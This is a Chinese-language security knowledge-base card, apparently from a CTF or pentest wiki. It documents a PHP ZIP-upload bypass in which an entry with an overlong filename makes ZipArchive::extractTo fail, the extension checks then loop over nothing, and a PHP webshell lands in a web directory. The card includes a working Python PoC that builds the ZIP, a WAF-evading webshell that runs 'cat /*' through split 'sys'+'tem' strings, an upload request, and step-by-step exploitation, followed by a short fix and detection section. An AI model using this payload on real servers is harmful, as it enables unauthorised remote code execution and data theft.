---
id: web-generic-file-upload-zip-extract-fail-close-skip-extension-check-webshell
title: ZIP 解压报错中断校验：超长文件名让 extractTo 失败后 close 档案，逐文件后缀检查被跳过，PHP 木马仍被移入 Web 目录
type: scenario
domain: web
path: web/generic/file-upload
technique: zip-extract-failure-close-skips-validation-webshell
tags:
- php
- zip
- file-upload
- waf-bypass
- ziparchive
- extract-failure
- webshell
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1091
  verified_at: '2026-12-12T22:26:22+08:00'
  notes: 已对照原文与4张图核对：unzip.php 源码 check_content 先做关键词/base64 检查（check_base 首轮即 return 缺陷）、extractTo 失败分支仅 close 不退出、之后逐文件后缀检查依赖同一 ZipArchive、move_file 用 glob 移入 upload/suimages，内容 WAF 用 sys+tem 拼接绕过，图04 访问 1.php 执行命令成功。机制已在本地 PHP 7.3.4 ZipArchive 实测：含 1.php 与 5000 个 A 超长名条目的 ZIP extractTo 返回 false、close 后 numFiles=0、校验循环 0 次、1.php 已成功落盘，与卡片描述一致。php -S 源码泄露部分由已验证卡 web-php-builtin-server-malformed-request-php-source-disclosure 覆盖，跳过合理；卡片无赛事名与 flag。未在目标环境运行 PoC。
url: /docs/web/generic/file-upload/web-generic-file-upload-zip-extract-fail-close-skip-extension-check-webshell/
draft: false
kb_aliases:
- 解压缩报错中断绕过 WAF
- extractTo 失败跳过校验
- 超长文件名中断解压
- ZipArchive close 后 numFiles 失效
- zip 上传内容关键词拼接绕过
- unzip.php 上传绕过
---

## 一句话结论

上传解压功能若在 `ZipArchive::extractTo()` 失败时只 `close()` 而不终止流程，并且后续“逐文件校验后缀/删除非图片”的循环依赖同一个已关闭的 ZipArchive 对象（`numFiles`/`statIndex` 失效），攻击者可以在 ZIP 里先放一个 PHP 木马、再放一个超长文件名条目让解压在中途报错，从而让木马跳过逐文件检查、随后被 `move_file` 移入 Web 可访问目录执行；配合把 `system` 等关键词拆成字符串拼接，可同时绕过内容关键词 WAF。

## 原理

- **上传流程**：上传的 ZIP 先做内容检查（`$zip->getFromName()` 取每个条目内容，用正则匹配 `eval|system|shell_exec|...` 等关键词，并做一次 base64 关键词检查），通过后 `mkdir` 随机临时目录并 `extractTo($path)`；之后遍历 `$zip->statIndex($i)` 做后缀检查（非 jpg/jpeg/png/gif 的 `unlink` 删除），最后 `move_file($path, $basePath)` 把临时目录剩余文件移入 `upload/suimages/`。
- **失败分支不退出**：代码 `if (!$zip->extractTo($path)) { $zip->close(); }`——解压失败时关闭了 ZipArchive，但没有 return/exit，流程继续往下走。
- **close 之后校验失效**：后续的逐文件循环用 `$zip->numFiles` 和 `$zip->statIndex($i)` 枚举条目。ZipArchive 关闭后再调用这些方法得不到条目（数量为 0/无效），循环整体空转，`check_extension()`（contains `unlink`）根本不会执行——已经解压落盘的文件一个都不会被删。
- **如何构造解压失败**：ZIP 内先放 `1.php`（会被成功写出），再放一个超长文件名条目（原文用 5000 个 `A`，`ZIP_STORED` 不压缩）。解压到该条目时超出文件系统单文件名长度限制（ENAMETOOLONG），`extractTo` 返回 false；此时 `1.php` 已在临时目录里。
- **木马如何进 Web 目录**：`move_file()` 用 `glob($path/*)` 枚举临时目录（不依赖 ZipArchive 对象），把剩余文件 `rename` 到 `$basePath`（`upload/suimages/`）；该目录 Web 可访问且 PHP 可解析，访问 `/upload/suimages/1.php` 即执行。
- **内容 WAF 绕过**：内容正则按完整关键词匹配。把 `system` 拆成 `$a="sys";$b="tem";$c=$a.$b;$c('cat /*');`，字符串字面量与拼接后的结果都不含 `system` 连续关键字，正则与 base64 关键词均不命中；此外 `check_base()` 在第一次循环就 return，实际只检查第一个 base64 关键词，本身也是缺陷。
- **路径穿越检查无关**：代码只拒绝文件名含 `../` 的条目，本攻击不需要穿越，文件名 1.php 与超长名均不含 `../`。

## 触发条件

- 上传接口接收 ZIP 并用 PHP ZipArchive 解压，解压后还有依赖同一对象枚举条目的后缀/内容检查。
- 解压失败分支只关闭句柄不终止流程（或错误处理可被触发且后续代码继续执行）。
- 传后文件被移动到 Web 可访问且解析 PHP 的目录（如 upload/ 子目录）。
- 攻击者可构造自定义 ZIP（条目顺序、超长文件名、存储方式可控）；接口无需认证或凭据可获取（原文环境为匿名上传）。

## 利用步骤

1. 用脚本构造 ZIP：条目 1 为 `1.php`，内容用字符串拼接拆分关键词（如 `<?php $a="sys";$b="tem";$c=$a.$b;$c('cat /*');`）；条目 2 为 5000 个 `A` 的超长文件名，内容随意；压缩方式 `ZIP_STORED`。
2. 上传该 ZIP 到解压接口。
3. 服务端内容检查通过（关键词不命中）→ `extractTo` 写出 `1.php` 后因超长文件名失败 → `close()` 后流程继续 → 逐文件后缀检查空转 → `move_file` 把 `1.php` 移入上传目录。
4. 访问 `upload/suimages/1.php` 并传参执行命令，确认 RCE。

## PoC

```python
import zipfile, io

mf = io.BytesIO()
with zipfile.ZipFile(mf, mode="w", compression=zipfile.ZIP_STORED) as zf:
    zf.writestr('1.php', b'<?php $a = "sys";$b = "tem";$c = $a.$b;$c(\'cat /*\');')
    zf.writestr('A' * 5000, b'AAAAA')

open("shell.zip", "wb").write(mf.getvalue())
```

```text
POST /unzip.php HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----b

------b
Content-Disposition: form-data; name="file"; filename="shell.zip"
Content-Type: application/zip

<shell.zip>
------b--
```

## 变体与关联

- 变体：任何“解压失败分支关对象/吞异常但继续执行”的写法都可用；引发失败的手段除超长文件名外，还可尝试非法条目名、磁盘配额、权限错误、损坏的压缩数据等（需保证失败发生在木马条目之后）。
- 变体：若不依赖 close 失效，也可利用“先解压后校验、失败残留”的路径（见 `[[web-generic-file-upload-import-extract-before-validate-cache-webshell]]`），机制不同但同样利用失败路径。
- 变体：内容关键词过滤可用字符串拼接、编码、注释拆分等通用手法绕过；本卡只保留与本链结合的最简形式。
- 关联：`[[web-generic-file-upload-oklite-update-zip-unmatched-move-root-webshell]]`（解压后按清单移动）、`[[web-generic-file-upload-thinkphp-admin-upload-unzip-webshell]]`（上传+解压两端点组合）等同为 ZIP 落 Web 目录类。
- 边界：需要目标存在该段逻辑（错误处理与校验共用 ZipArchive 对象）；若代码在失败分支直接 exit 或使用独立目录列举校验，链条不成立；上传目录需可解析 PHP。

## 检测与防御

- 修复：解压失败立即终止并清理临时目录；校验不要依赖可能已被关闭的 ZipArchive 状态，改为先完整校验条目清单（后缀白名单、路径规范化、条目大小/名字长度限制）再解压；解压与校验使用独立文件清单。
- 加固：上传目录禁止脚本执行；限制 ZIP 条目名长度与总量，拒绝异常条目；内容检测使用语义/字节码层面而非关键词。
- 检测：ZIP 中出现超长文件名条目（数千字节）或条目数与声明不符；解压错误日志后紧跟文件移动动作；上传目录出现 `.php` 文件；请求体中出现 `$a="sys"` 式关键词拆分载荷。
